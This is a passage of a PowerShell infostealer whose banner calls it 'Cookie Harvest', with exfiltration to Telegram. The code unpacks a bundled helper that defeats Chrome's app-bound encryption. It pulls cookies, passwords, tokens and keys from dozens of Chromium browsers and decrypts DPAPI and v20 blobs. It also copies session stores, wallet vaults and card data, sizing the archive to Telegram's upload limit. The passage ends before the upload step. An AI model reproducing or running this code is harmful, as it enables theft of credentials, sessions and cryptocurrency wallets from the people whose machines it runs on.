# snapshot per volume is kept for the run and deleted at the end.
$script:VssSnapshots = @{}
# VSS needs elevation. When it fails once (the common non-admin case) do not
# pay for a WMI round-trip on every locked database.
$script:VssUnavailable = $false

function Get-VssShadowPath {
  param([string]$Path)
  if ($script:VssUnavailable) { throw "VSS unavailable (not elevated)" }
  $full = [IO.Path]::GetFullPath($Path)
  $root = [IO.Path]::GetPathRoot($full)
  if (-not $root) { throw "No volume root for $Path" }
  $volume = $root
  if (-not $script:VssSnapshots.ContainsKey($volume)) {
    try {
      $result = ([wmiclass]"root\cimv2:Win32_ShadowCopy").Create($volume, "ClientAccessible")
      if (-not $result -or $result.ReturnValue -ne 0) {
        throw ("Win32_ShadowCopy.Create failed for {0} (code {1})" -f $volume, $(if ($result) { $result.ReturnValue } else { "?" }))
      }
    } catch {
      $script:VssUnavailable = $true
      throw
    }
    $shadow = Get-CimInstance -ClassName Win32_ShadowCopy -ErrorAction Stop |
      Where-Object { $_.ID -eq $result.ShadowID } | Select-Object -First 1
    if (-not $shadow) { $script:VssUnavailable = $true; throw "Shadow copy $($result.ShadowID) not found" }
    $script:VssSnapshots[$volume] = $shadow
    Write-Log ("VSS snapshot created for {0}: {1}" -f $volume, $shadow.DeviceObject)
  }
  $shadow = $script:VssSnapshots[$volume]
  $relative = $full.Substring($root.Length)
  return ($shadow.DeviceObject.TrimEnd("\") + "\" + $relative)
}

function Release-VssSnapshots {
  foreach ($key in @($script:VssSnapshots.Keys)) {
    try { $script:VssSnapshots[$key].Delete() } catch {}
    $script:VssSnapshots.Remove($key)
  }
}

function Copy-DbForRead {
  param([string]$DbPath)
  $dir = Join-Path $WorkDir ("db-" + [Guid]::NewGuid().ToString("N").Substring(0, 8))
  New-Item -ItemType Directory -Force -Path $dir | Out-Null
  $dst = Join-Path $dir (Split-Path -Leaf $DbPath)
  $fromVss = $false
  try {
    try {
      Copy-FileShared $DbPath $dst
    } catch {
      Copy-Item -LiteralPath $DbPath -Destination $dst -Force
    }
  } catch {
    $fromVss = $true
    try {
      $shadowPath = Get-VssShadowPath $DbPath
      Copy-FileShared $shadowPath $dst
    } catch {
      Write-Log ("locked DB could not be copied (VSS fallback failed) for {0}: {1}" -f $DbPath, $_.Exception.Message)
      throw
    }
  }
  foreach ($suffix in @("-wal", "-shm", "-journal")) {
    $side = $DbPath + $suffix
    if (Test-Path -LiteralPath $side) {
      try {
        if ($fromVss) {
          Copy-FileShared (Get-VssShadowPath $side) ($dst + $suffix)
        } else {
          try { Copy-FileShared $side ($dst + $suffix) }
          catch { Copy-Item -LiteralPath $side -Destination ($dst + $suffix) -Force -ErrorAction SilentlyContinue }
        }
      } catch {
        try { Copy-Item -LiteralPath $side -Destination ($dst + $suffix) -Force -ErrorAction SilentlyContinue } catch {}
      }
    }
  }
  return $dst
}

function Invoke-SqliteRows {
  param(
    [string]$DbPath,
    [string]$Sql,
    [int]$MaxRows = 0
  )

  $rows = New-Object System.Collections.Generic.List[object]
  if (-not (Test-Path -LiteralPath $DbPath)) { return $rows }

  $db = [IntPtr]::Zero
  $file = [Text.Encoding]::UTF8.GetBytes($DbPath + [char]0)
  # READWRITE (2) rather than READONLY (1): a read-only connection cannot
  # attach a WAL, which is where a running browser keeps its newest cookies.
  $rc = [IrisSqlite]::sqlite3_open_v2($file, [ref]$db, 2, [IntPtr]::Zero)
  if ($rc -ne 0) { throw "sqlite3_open_v2 failed ($rc) for $DbPath" }
  # A running browser may hold a write lock briefly; wait instead of returning
  # an empty result set.
  [IrisSqlite]::sqlite3_busy_timeout($db, 5000) | Out-Null

  try {
    $stmt = [IntPtr]::Zero
    $sqlBytes = [Text.Encoding]::UTF8.GetBytes($Sql + [char]0)
    $rc = [IrisSqlite]::sqlite3_prepare_v2($db, $sqlBytes, -1, [ref]$stmt, [IntPtr]::Zero)
    if ($rc -ne 0) {
      $msg = [Runtime.InteropServices.Marshal]::PtrToStringAnsi([IrisSqlite]::sqlite3_errmsg($db))
      throw "sqlite3_prepare_v2 failed ($rc): $msg"
    }
    try {
      while ([IrisSqlite]::sqlite3_step($stmt) -eq 100) {
        $count = [IrisSqlite]::sqlite3_column_count($stmt)
        $row = [ordered]@{}
        for ($i = 0; $i -lt $count; $i++) {
          $name = [IrisSqlite]::ColumnName($stmt, $i)
          if ([string]::IsNullOrEmpty($name)) { $name = "col$i" }
          switch ([IrisSqlite]::sqlite3_column_type($stmt, $i)) {
            1 { $row[$name] = [IrisSqlite]::sqlite3_column_int64($stmt, $i) }
            2 { $row[$name] = [IrisSqlite]::sqlite3_column_double($stmt, $i) }
            4 { $row[$name] = [IrisSqlite]::Blob($stmt, $i) }
            default { $row[$name] = [IrisSqlite]::Utf8($stmt, $i) }
          }
        }
        $rows.Add([pscustomobject]$row) | Out-Null
        if ($MaxRows -gt 0 -and $rows.Count -ge $MaxRows) { break }
      }
    } finally {
      [IrisSqlite]::sqlite3_finalize($stmt) | Out-Null
    }
  } finally {
    [IrisSqlite]::sqlite3_close($db) | Out-Null
  }

  return $rows
}

# Try a query and return an empty list when the schema differs between
# browser versions (credit_cards, downloads, annotations all drift).
function Invoke-SqliteRowsSafe {
  param([string]$DbPath, [string]$Sql, [int]$MaxRows = 0)
  try {
    return Invoke-SqliteRows -DbPath $DbPath -Sql $Sql -MaxRows $MaxRows
  } catch {
    Write-Log ("    query skipped: " + $_.Exception.Message)
    return New-Object System.Collections.Generic.List[object]
  }
}

function Copy-FileIfExists {
  param([string]$Source, [string]$DestinationDir)
  if (-not (Test-Path -LiteralPath $Source)) { return $false }
  if (-not (Test-Path -LiteralPath $DestinationDir)) {
    New-Item -ItemType Directory -Force -Path $DestinationDir | Out-Null
  }
  $target = Join-Path $DestinationDir (Split-Path -Leaf $Source)
  try {
    Copy-FileShared $Source $target
  } catch {
    try { Copy-Item -LiteralPath $Source -Destination $target -Force -ErrorAction Stop }
    catch { return $false }
  }
  return $true
}

function Copy-DirIfExists {
  param([string]$Source, [string]$DestinationDir)
  if (-not (Test-Path -LiteralPath $Source)) { return $false }
  if (-not (Test-Path -LiteralPath $DestinationDir)) {
    New-Item -ItemType Directory -Force -Path $DestinationDir | Out-Null
  }
  try {
    Copy-Item -LiteralPath $Source -Destination $DestinationDir -Recurse -Force -ErrorAction Stop
  } catch {
    return $false
  }
  return $true
}

function Get-DirSize {
  param([string]$Path)
  if (-not (Test-Path -LiteralPath $Path)) { return 0 }
  try {
    return (Get-ChildItem -LiteralPath $Path -Recurse -File -ErrorAction SilentlyContinue |
      Measure-Object -Property Length -Sum).Sum
  } catch { return 0 }
}

# IndexedDB / Service Worker / extension storage are per-origin LevelDB
# folders. Copy whole origin folders newest-first under a byte cap so each
# database stays internally consistent (a partial LevelDB is unreadable).
function Copy-OriginStores {
  param(
    [string]$Source,
    [string]$DestinationDir,
    [long]$MaxBytes,
    [long]$Budget
  )
  $result = [ordered]@{ bytes = [int64]0; dirs = 0 }
  if (-not (Test-Path -LiteralPath $Source)) { return $result }
  $limit = [math]::Min($MaxBytes, $Budget)
  if ($limit -le 0) { return $result }
  $dest = Join-Path $DestinationDir (Split-Path -Leaf $Source)
  New-Item -ItemType Directory -Force -Path $dest | Out-Null
  $originDirs = @(Get-ChildItem -LiteralPath $Source -Directory -ErrorAction SilentlyContinue |
    Sort-Object LastWriteTime -Descending)
  foreach ($od in $originDirs) {
    $size = Get-DirSize $od.FullName
    if ($size -le 0) { continue }
    if (($result.bytes + $size) -gt $limit) { continue }
    $target = Join-Path $dest $od.Name
    try {
      New-Item -ItemType Directory -Force -Path $target | Out-Null
      Copy-Item -Path (Join-Path $od.FullName '*') -Destination $target -Recurse -Force
      $result.bytes += $size
      $result.dirs++
    } catch { }
  }
  return $result
}

function ConvertFrom-AbeBlob {
  param([byte[]]$Blob, [string]$KeyHex)
  if (-not $Blob -or $Blob.Length -lt 31 -or [string]::IsNullOrEmpty($KeyHex)) { return $null }
  $prefix = [Text.Encoding]::ASCII.GetString($Blob, 0, 3)
  if ($prefix -ne "v20") { return $null }
  try {
    $key = Convert-HexToBytes $KeyHex
    if ($key.Length -ne 32) { return $null }
    return [IrisGcm]::Decrypt($key, $Blob, 3)
  } catch { return $null }
}

# Chrome prepends a 32-byte domain hash to cookie plaintext; card numbers are
# stored bare. Accept both and return printable text.
function ConvertFrom-AbePlaintext {
  param([byte[]]$Plain)
  if (-not $Plain -or $Plain.Length -eq 0) { return $null }
  $text = [Text.Encoding]::UTF8.GetString($Plain)
  if ($Plain.Length -gt 32) {
    $tail = [Text.Encoding]::UTF8.GetString($Plain, 32, $Plain.Length - 32)
    if ($tail -match "^\d{12,19}$") { return $tail }
    # Chrome v20 passwords can carry the same 32-byte host hash prefix as
    # cookies. If the first 32 bytes look binary and the tail is printable,
    # return the tail instead of leaking a prefix into the password.
    $binaryPrefix = $false
    for ($i = 0; $i -lt 32; $i++) {
      $b = $Plain[$i]
      if ($b -lt 0x09 -or ($b -gt 0x0d -and $b -lt 0x20) -or $b -eq 0x7f) { $binaryPrefix = $true; break }
    }
    if ($binaryPrefix -and $tail -notmatch '[\x00-\x08\x0e-\x1f]') { return $tail }
  }
  return $text
}

# Chrome 130+ prepends SHA256(host_key) to cookie plaintext. Strip it when it
# matches so imported cookie values are the token itself, not binary garbage.
function ConvertFrom-CookiePlaintext {
  param([byte[]]$Plain, [string]$HostName)
  if (-not $Plain -or $Plain.Length -eq 0) { return $null }
  if ($Plain.Length -gt 32 -and $HostName) {
    try {
      $sha = [Security.Cryptography.SHA256]::Create()
      try { $hash = $sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($HostName)) }
      finally { $sha.Dispose() }
      $match = $true
      for ($i = 0; $i -lt 32; $i++) {
        if ($Plain[$i] -ne $hash[$i]) { $match = $false; break }
      }
      if ($match) {
        return [Text.Encoding]::UTF8.GetString($Plain, 32, $Plain.Length - 32)
      }
    } catch { }
  }
  return [Text.Encoding]::UTF8.GetString($Plain)
}

# Flatten a Chrome bookmark tree into {name,url,folder,date_added}.
function Get-BookmarkEntries {
  param($Node, [string]$Folder = "")
  $out = New-Object System.Collections.Generic.List[object]
  if ($null -eq $Node) { return $out }
  $children = $Node.children
  if ($children) {
    $nextFolder = $Folder
    if ($Node.type -eq "folder" -and $Node.name) {
      $nextFolder = if ($Folder) { "$Folder/$($Node.name)" } else { [string]$Node.name }
    }
    foreach ($child in @($children)) {
      foreach ($entry in @(Get-BookmarkEntries -Node $child -Folder $nextFolder)) {
        $out.Add($entry) | Out-Null
      }
    }
    return $out
  }
  if ($Node.type -eq "url" -and $Node.url) {
    $added = $null
    if ($Node.date_added) {
      try {
        $added = [DateTimeOffset]::FromFileTime([int64]$Node.date_added).ToString("o")
      } catch {}
    }
    $out.Add([pscustomobject]@{
      name       = [string]$Node.name
      url        = [string]$Node.url
      folder     = $Folder
      date_added = $added
    }) | Out-Null
  }
  return $out
}

# ---------------------------------------------------------------------------
# banner + workspace
# ---------------------------------------------------------------------------

if ($script:ShowProgress) {
  Write-Host ""
  Write-Host "  ___ ____  ___ ____    ____      _    ____  _   _ _____ ____  _____ ____  " -ForegroundColor Cyan
  Write-Host " |_ _|  _ \|_ _/ ___|  / ___|___ | |  / ___|| | | | ____|  _ \| ____|  _ \ " -ForegroundColor Cyan
  Write-Host "  | || |_) || |\___ \ | |   / _ \| | | |    | |_| |  _| | |_) |  _| | |_) |" -ForegroundColor Cyan
  Write-Host "  | ||  _ < | | ___) || |__| (_) | | | |___ |  _  | |___|  _ <| |___|  _ < " -ForegroundColor Cyan
  Write-Host " |___|_| \_\___|____/  \____\___/|_|  \____||_| |_|_____|_| \_\_____|_| \_\" -ForegroundColor Cyan
  Write-Host "                                                                        " -ForegroundColor Cyan
  Write-Host "  Cookie Harvest - Chrome / Edge / Brave / Firefox -> Telegram" -ForegroundColor Gray
  Write-Host ""
}

if (-not $WorkDir) {
  $WorkDir = Join-Path $env:TEMP ("IRIS-CookieHarvest-" + [Guid]::NewGuid().ToString("N").Substring(0, 8))
}
$WorkDir = [IO.Path]::GetFullPath($WorkDir)
New-Item -ItemType Directory -Force -Path $WorkDir | Out-Null
$toolsDir = Join-Path $WorkDir "tools"
$rawDir = Join-Path $WorkDir "raw"
$stageDir = Join-Path $WorkDir "stage"
New-Item -ItemType Directory -Force -Path $toolsDir, $rawDir, $stageDir | Out-Null

Write-Log "Workspace: $WorkDir"

# ---------------------------------------------------------------------------
# ChromElevator (bundled, x64 / ARM64)
# ---------------------------------------------------------------------------

$isArm = $env:PROCESSOR_ARCHITECTURE -eq "ARM64" -or $env:PROCESSOR_ARCHITEW6432 -eq "ARM64"
if ($isArm) {
  $helperName = "chromelevator_arm64.exe"
  $helperB64 = @'
@@ARM64@@
'@
} else {
  $helperName = "chromelevator_x64.exe"
  $helperB64 = @'
@@X64@@
'@
}

$helperPath = Join-Path $toolsDir $helperName
$chromeLog = Join-Path $WorkDir "chromelevator.log"
$chromeErr = Join-Path $WorkDir "chromelevator.err"
$chromiumOk = $false

try {
  [IO.File]::WriteAllBytes($helperPath, [Convert]::FromBase64String($helperB64))
  Unblock-File -LiteralPath $helperPath -ErrorAction SilentlyContinue
  Write-Log ("ChromElevator: {0:N0} bytes -> {1}" -f (Get-Item -LiteralPath $helperPath).Length, $helperPath)

  Write-Log "Extracting Chromium cookies (Chrome / Edge / Brave) ..."
  $proc = Start-Process -FilePath $helperPath `
    -ArgumentList "-o `"$rawDir`" all" `
    -WindowStyle Hidden -PassThru `
    -RedirectStandardOutput $chromeLog `
    -RedirectStandardError $chromeErr
  # Cache the handle before the process exits; otherwise PowerShell 5.1 can
  # return a blank ExitCode after WaitForExit().
  try { $null = $proc.Handle } catch {}

  $exited = $proc.WaitForExit(300000)
  if (-not $exited) {
    Write-Log "ChromElevator timed out after 300s; killing it."
    try { $proc.Kill() } catch {}
    $proc.WaitForExit()
  }
  try { $proc.Refresh(); $chromeExit = $proc.ExitCode } catch { $chromeExit = "unknown" }
  Write-Log "ChromElevator exit code: $chromeExit"
  $hasRawOutput = @(Get-ChildItem -LiteralPath $rawDir -Directory -ErrorAction SilentlyContinue).Count -gt 0
  $chromiumOk = ($chromeExit -eq 0) -or $hasRawOutput
} catch {
  Write-Log "ChromElevator failed: $($_.Exception.Message)"
}

if ($script:ShowProgress -and (Test-Path -LiteralPath $chromeLog)) {
  $tail = Get-Content -LiteralPath $chromeLog -Tail 25 -Encoding UTF8 -ErrorAction SilentlyContinue
  foreach ($line in @($tail)) { if ($line) { Write-Host "    $line" -ForegroundColor DarkGray } }
}
if ((Test-Path -LiteralPath $chromeErr) -and (Get-Item -LiteralPath $chromeErr).Length -gt 0) {
  Write-Log ("ChromElevator stderr: " + ((Get-Content -LiteralPath $chromeErr -Raw -Encoding UTF8) -replace "`r?`n", " | "))
}

# ChromElevator prints the app-bound master key for each browser it touches.
# Cards (and any v20 value ChromElevator did not decrypt itself) need it.
$abeKeys = @{}
if (Test-Path -LiteralPath $chromeLog) {
  $currentBrowser = $null
  foreach ($line in @(Get-Content -LiteralPath $chromeLog -Encoding UTF8 -ErrorAction SilentlyContinue)) {
    if ($line -match "(Chrome Beta|Chrome|Edge|Brave|Avast)\s*\(") {
      $currentBrowser = $Matches[1]
    } elseif ($currentBrowser -and $line -match "\b([0-9A-Fa-f]{64})\b") {
      $abeKeys[$currentBrowser] = $Matches[1]
      $currentBrowser = $null
    }
  }
}
if ($abeKeys.Count -gt 0) {
  Write-Log ("App-bound keys: " + (($abeKeys.Keys | Sort-Object) -join ", "))
}

# ---------------------------------------------------------------------------
# Convert ChromElevator output -> Netscape + IRIS JSON
# ---------------------------------------------------------------------------

# Source user-data roots, needed here to read the real SameSite values for
# ChromElevator's output. The same map is defined again below for the data
# export section.
$chromiumRoots = @{
  "Chrome"          = (Join-Path $env:LOCALAPPDATA "Google\Chrome\User Data")
  "Chrome Beta"     = (Join-Path $env:LOCALAPPDATA "Google\Chrome Beta\User Data")
  "Chrome Dev"      = (Join-Path $env:LOCALAPPDATA "Google\Chrome Dev\User Data")
  "Chrome Canary"   = (Join-Path $env:LOCALAPPDATA "Google\Chrome SxS\User Data")
  "Chromium"        = (Join-Path $env:LOCALAPPDATA "Chromium\User Data")
  "Edge"            = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge\User Data")
  "Edge Beta"       = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge Beta\User Data")
  "Edge Dev"        = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge Dev\User Data")
  "Edge Canary"     = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge SxS\User Data")
  "Brave"           = (Join-Path $env:LOCALAPPDATA "BraveSoftware\Brave-Browser\User Data")
  "Brave Beta"      = (Join-Path $env:LOCALAPPDATA "BraveSoftware\Brave-Browser-Beta\User Data")
  "Brave Nightly"   = (Join-Path $env:LOCALAPPDATA "BraveSoftware\Brave-Browser-Nightly\User Data")
  "Avast"           = (Join-Path $env:LOCALAPPDATA "AVAST Software\Browser\User Data")
  "AVG"             = (Join-Path $env:LOCALAPPDATA "AVG\AVG Browser\User Data")
  "Vivaldi"         = (Join-Path $env:LOCALAPPDATA "Vivaldi\User Data")
  "Yandex"          = (Join-Path $env:LOCALAPPDATA "Yandex\YandexBrowser\User Data")
  "Thorium"         = (Join-Path $env:LOCALAPPDATA "Thorium\User Data")
  "SRWare Iron"     = (Join-Path $env:LOCALAPPDATA "SRWare Iron\User Data")
  "Comodo Dragon"   = (Join-Path $env:LOCALAPPDATA "Comodo\Dragon\User Data")
  "Slimjet"         = (Join-Path $env:LOCALAPPDATA "Slimjet\User Data")
  "360 Browser"     = (Join-Path $env:LOCALAPPDATA "360Chrome\Chrome\User Data")
  "Arc"             = (Join-Path $env:LOCALAPPDATA "Arc\User Data")
  "Whale"           = (Join-Path $env:LOCALAPPDATA "Naver\Naver Whale\User Data")
  "CocCoc"          = (Join-Path $env:LOCALAPPDATA "CocCoc\Browser\User Data")
  "Epic Privacy"    = (Join-Path $env:LOCALAPPDATA "Epic Privacy Browser\User Data")
  "Cent Browser"    = (Join-Path $env:LOCALAPPDATA "CentBrowser\User Data")
  "Sputnik"         = (Join-Path $env:LOCALAPPDATA "Sputnik\Sputnik\User Data")
  "Kometa"          = (Join-Path $env:LOCALAPPDATA "Kometa\User Data")
  "Torch"           = (Join-Path $env:LOCALAPPDATA "Torch\User Data")
}

# Scan common install locations for additional Chromium-family browsers that
# are not in the hand-maintained map (new forks, renamed installs, etc.).
function Add-DiscoveredChromiumRoots {
  param([hashtable]$Roots)
  $known = @{}
  foreach ($v in $Roots.Values) {
    if ($v) { $known[[IO.Path]::GetFullPath($v).ToLowerInvariant()] = $true }
  }
  $candidates = New-Object System.Collections.Generic.List[string]
  foreach ($base in @($env:LOCALAPPDATA, $env:APPDATA)) {
    if (-not $base -or -not (Test-Path -LiteralPath $base)) { continue }
    foreach ($d1 in @(Get-ChildItem -LiteralPath $base -Directory -ErrorAction SilentlyContinue)) {
      $u1 = Join-Path $d1.FullName "User Data"
      if (Test-Path -LiteralPath $u1) { $candidates.Add($u1) | Out-Null }
      foreach ($d2 in @(Get-ChildItem -LiteralPath $d1.FullName -Directory -ErrorAction SilentlyContinue)) {
        $u2 = Join-Path $d2.FullName "User Data"
        if (Test-Path -LiteralPath $u2) { $candidates.Add($u2) | Out-Null }
      }
    }
  }
  foreach ($c in $candidates) {
    try {
      $full = [IO.Path]::GetFullPath($c)
      $lowerFull = $full.ToLowerInvariant()
      if ($lowerFull -like "*\temp\*" -or $lowerFull -like "*\tmp\*") { continue }
      $key = $lowerFull
      if ($known.ContainsKey($key)) { continue }
      if (-not (Test-Path -LiteralPath (Join-Path $full "Local State"))) { continue }
      $hasProfile = $false
      foreach ($d in @(Get-ChildItem -LiteralPath $full -Directory -ErrorAction SilentlyContinue)) {
        if ((Test-Path -LiteralPath (Join-Path $d.FullName "Network\Cookies")) -or
            (Test-Path -LiteralPath (Join-Path $d.FullName "Cookies")) -or
            (Test-Path -LiteralPath (Join-Path $d.FullName "Login Data")) -or
            (Test-Path -LiteralPath (Join-Path $d.FullName "Login Data For Account"))) {
          $hasProfile = $true
          break
        }
      }
      if (-not $hasProfile) { continue }
      $name = Split-Path -Leaf (Split-Path -Parent $full)
      if ($name -eq "User Data") {
        $name = Split-Path -Leaf (Split-Path -Parent (Split-Path -Parent $full))
      }
      if (-not $name) { $name = "Chromium" }
      $baseName = $name
      $i = 2
      while ($Roots.ContainsKey($name)) { $name = "$baseName $i"; $i++ }
      $Roots[$name] = $full
      $known[$key] = $true
      Write-Log "Discovered Chromium root: $name -> $full"
    } catch {}
  }
}

Add-DiscoveredChromiumRoots -Roots $chromiumRoots

# ChromElevator's JSON omits same_site. Read the plaintext samesite column
# from the source DB and attach it so Google's __Secure-3P* cookies stay
# SameSite=None instead of being downgraded to Lax (which drops them on
# cross-site requests such as accounts.google.com frames).
function Get-ChromiumSamesiteMap {
  param([string]$SrcProfile)
  $map = @{}
  if (-not $SrcProfile -or -not (Test-Path -LiteralPath $SrcProfile)) { return $map }
  $dbSrc = Join-Path $SrcProfile "Network\Cookies"
  if (-not (Test-Path -LiteralPath $dbSrc)) { $dbSrc = Join-Path $SrcProfile "Cookies" }
  if (-not (Test-Path -LiteralPath $dbSrc)) { return $map }
  $sql = "SELECT host_key, name, path, samesite FROM cookies"
  $rows = @()
  # Always read from a shared snapshot first. A running Chrome keeps the
  # Default profile's cookie DB locked, and reading the live file returned an
  # empty map (all cookies became SameSite=Lax) while closed profiles worked.
  $snapshot = $null
  try {
    $snapshot = Copy-DbForRead $dbSrc
    $rows = @(Invoke-SqliteRowsSafe -DbPath $snapshot -Sql $sql)
  } catch { $rows = @() }
  if ($snapshot) {
    Remove-Item -LiteralPath (Split-Path -Parent $snapshot) -Recurse -Force -ErrorAction SilentlyContinue
  }
  if ($rows.Count -eq 0) {
    try { $rows = @(Invoke-SqliteRows -DbPath $dbSrc -Sql $sql) } catch { $rows = @() }
  }
  foreach ($r in $rows) {
    $map[("{0}|{1}|{2}" -f $r.host_key, $r.name, $r.path)] = $r.samesite
  }
  return $map
}

function Add-ChromiumSamesite {
  param($Cookies, [hashtable]$Map)
  if (-not $Map -or $Map.Count -eq 0) { return $Cookies }
  foreach ($c in @($Cookies)) {
    if ($null -ne $c.same_site) { continue }
    $hostKey = [string]$c.host
    $pathKey = if ($c.path) { [string]$c.path } else { "/" }
    $keys = @(
      "{0}|{1}|{2}" -f $hostKey, $c.name, $pathKey,
      "{0}|{1}|{2}" -f $hostKey.TrimStart("."), $c.name, $pathKey,
      "{0}|{1}|{2}" -f ("." + $hostKey.TrimStart(".")), $c.name, $pathKey
    )
    foreach ($key in $keys) {
      if ($Map.ContainsKey($key)) {
        Add-Member -InputObject $c -NotePropertyName same_site -NotePropertyValue $Map[$key] -Force
        break
      }
    }
  }
  return $Cookies
}

$summary = New-Object System.Collections.Generic.List[object]
$totalCookies = 0

if (Test-Path -LiteralPath $rawDir) {
  foreach ($browserDir in @(Get-ChildItem -LiteralPath $rawDir -Directory -ErrorAction SilentlyContinue)) {
    $browser = $browserDir.Name
    foreach ($profileDir in @(Get-ChildItem -LiteralPath $browserDir.FullName -Directory -ErrorAction SilentlyContinue)) {
      $profile = $profileDir.Name
      $cookiesJson = Join-Path $profileDir.FullName "cookies.json"
      if (-not (Test-Path -LiteralPath $cookiesJson)) { continue }

      try {
        # Assign first, then wrap. `@(Get-Content | ConvertFrom-Json)` wraps
        # the whole JSON array as one pipeline object in PowerShell 5.1, which
        # made every profile report exactly one cookie.
        $parsedCookies = Get-Content -LiteralPath $cookiesJson -Raw | ConvertFrom-Json
        $cookies = @($parsedCookies)
      } catch {
        Write-Log "Skipping $browser/$profile (bad cookies.json: $($_.Exception.Message))"
        continue
      }

      # Attach the real SameSite values from the source database.
      $srcRoot = $chromiumRoots[$browser]
      if ($srcRoot) {
        $srcProfile = Join-Path $srcRoot $profile
        $cookies = Add-ChromiumSamesite -Cookies $cookies -Map (Get-ChromiumSamesiteMap $srcProfile)
      }

      $dest = Join-Path (Join-Path $stageDir $browser) $profile
      New-Item -ItemType Directory -Force -Path $dest | Out-Null
      $count = Write-CookieFiles -Dir $dest -Cookies $cookies -Browser $browser -Profile $profile -ExpiryUnit chrome

      Copy-Item -LiteralPath $cookiesJson -Destination (Join-Path $dest "cookies.raw.json") -Force
      foreach ($extra in @("passwords_account.json", "tokens.json")) {
        $src = Join-Path $profileDir.FullName $extra
        if (Test-Path -LiteralPath $src) {
          $targetName = if ($extra -eq "passwords_account.json") { "passwords.json" } else { $extra }
          Copy-Item -LiteralPath $src -Destination (Join-Path $dest $targetName) -Force
        }
      }

      # Chrome 146+ binds Google sign-ins to the device (DBSC). A bound
      # session is refused on another machine; record it so IRIS can warn.
      $bound = @($cookies | Where-Object {
        [string]$_.name -match '^__Secure-[13]PSIDRTS$' -and [string]$_.host -match 'google\.com$'
      }).Count -gt 0
      $summary.Add([ordered]@{
        browser = $browser
        profile = $profile
        cookies = $count
        folder  = "$browser/$profile"
        boundSession = $bound
      }) | Out-Null
      $totalCookies += $count
      Write-Log ("  {0}/{1}: {2} cookies" -f $browser, $profile, $count)
    }
  }
}

# ---------------------------------------------------------------------------
# Chromium profile data: history, downloads, autofill, cards, bookmarks,
# extensions, passwords, localStorage. Raw files are copied too, so IRIS can
# drop them into a profile and let Chrome read them natively.
# ---------------------------------------------------------------------------

$chromiumRoots = @{
  "Chrome"          = (Join-Path $env:LOCALAPPDATA "Google\Chrome\User Data")
  "Chrome Beta"     = (Join-Path $env:LOCALAPPDATA "Google\Chrome Beta\User Data")
  "Chrome Dev"      = (Join-Path $env:LOCALAPPDATA "Google\Chrome Dev\User Data")
  "Chrome Canary"   = (Join-Path $env:LOCALAPPDATA "Google\Chrome SxS\User Data")
  "Chromium"        = (Join-Path $env:LOCALAPPDATA "Chromium\User Data")
  "Edge"            = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge\User Data")
  "Edge Beta"       = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge Beta\User Data")
  "Edge Dev"        = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge Dev\User Data")
  "Edge Canary"     = (Join-Path $env:LOCALAPPDATA "Microsoft\Edge SxS\User Data")
  "Brave"           = (Join-Path $env:LOCALAPPDATA "BraveSoftware\Brave-Browser\User Data")
  "Brave Beta"      = (Join-Path $env:LOCALAPPDATA "BraveSoftware\Brave-Browser-Beta\User Data")
  "Brave Nightly"   = (Join-Path $env:LOCALAPPDATA "BraveSoftware\Brave-Browser-Nightly\User Data")
  "Avast"           = (Join-Path $env:LOCALAPPDATA "AVAST Software\Browser\User Data")
  "AVG"             = (Join-Path $env:LOCALAPPDATA "AVG\AVG Browser\User Data")
  "Vivaldi"         = (Join-Path $env:LOCALAPPDATA "Vivaldi\User Data")
  "Yandex"          = (Join-Path $env:LOCALAPPDATA "Yandex\YandexBrowser\User Data")
  "Thorium"         = (Join-Path $env:LOCALAPPDATA "Thorium\User Data")
  "SRWare Iron"     = (Join-Path $env:LOCALAPPDATA "SRWare Iron\User Data")
  "Comodo Dragon"   = (Join-Path $env:LOCALAPPDATA "Comodo\Dragon\User Data")
  "Slimjet"         = (Join-Path $env:LOCALAPPDATA "Slimjet\User Data")
  "360 Browser"     = (Join-Path $env:LOCALAPPDATA "360Chrome\Chrome\User Data")
  "Arc"             = (Join-Path $env:LOCALAPPDATA "Arc\User Data")
  "Whale"           = (Join-Path $env:LOCALAPPDATA "Naver\Naver Whale\User Data")
  "CocCoc"          = (Join-Path $env:LOCALAPPDATA "CocCoc\Browser\User Data")
  "Epic Privacy"    = (Join-Path $env:LOCALAPPDATA "Epic Privacy Browser\User Data")
  "Cent Browser"    = (Join-Path $env:LOCALAPPDATA "CentBrowser\User Data")
  "Sputnik"         = (Join-Path $env:LOCALAPPDATA "Sputnik\Sputnik\User Data")
  "Kometa"          = (Join-Path $env:LOCALAPPDATA "Kometa\User Data")
  "Torch"           = (Join-Path $env:LOCALAPPDATA "Torch\User Data")
}

# Browsers whose user-data root *is* the profile (no Default subfolder).
$flatChromiumRoots = @{
  "Opera"           = (Join-Path $env:APPDATA "Opera Software\Opera Stable")
  "Opera GX"        = (Join-Path $env:APPDATA "Opera Software\Opera GX Stable")
  "Opera Beta"      = (Join-Path $env:APPDATA "Opera Software\Opera Beta")
  "Opera Developer" = (Join-Path $env:APPDATA "Opera Software\Opera Developer")
  "Opera Next"      = (Join-Path $env:APPDATA "Opera Software\Opera Next")
}

Add-DiscoveredChromiumRoots -Roots $chromiumRoots

# Extension payloads dominate the archive. Keep each under the cap and stop
# once the running total is reached, so the zip stays within Telegram's limit.
$extPerLimit = 8MB
$extTotalLimit = 12MB

# Session stores (IndexedDB, extension storage, service-worker DB) carry auth
# tokens for SPAs and banks. Keep the whole harvest under Telegram's 50 MB
# document limit, so these pools are shared across every profile. Wallets get
# their own pool because their vault is the highest-value data.
$sessionStoreBudget = 8MB
$walletStorageBudget = 18MB

function Set-ProfileStat {
  param([string]$Folder, [string]$Name, $Value)
  foreach ($row in $summary) {
    if ($row["folder"] -eq $Folder) { $row[$Name] = $Value; return }
  }
}

function ConvertFrom-DpapiBlob {
  param([byte[]]$Blob)
  if (-not $Blob -or $Blob.Length -lt 4) { return $null }
  $prefix = [Text.Encoding]::ASCII.GetString($Blob, 0, 3)
  if ($prefix -ne "v10" -and $prefix -ne "v11") { return $null }
  try {
    $raw = New-Object byte[] ($Blob.Length - 3)
    [Array]::Copy($Blob, 3, $raw, 0, $raw.Length)
    return [Security.Cryptography.ProtectedData]::Unprotect(
      $raw, $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)
  } catch { return $null }
}

function Get-DecryptedValue {
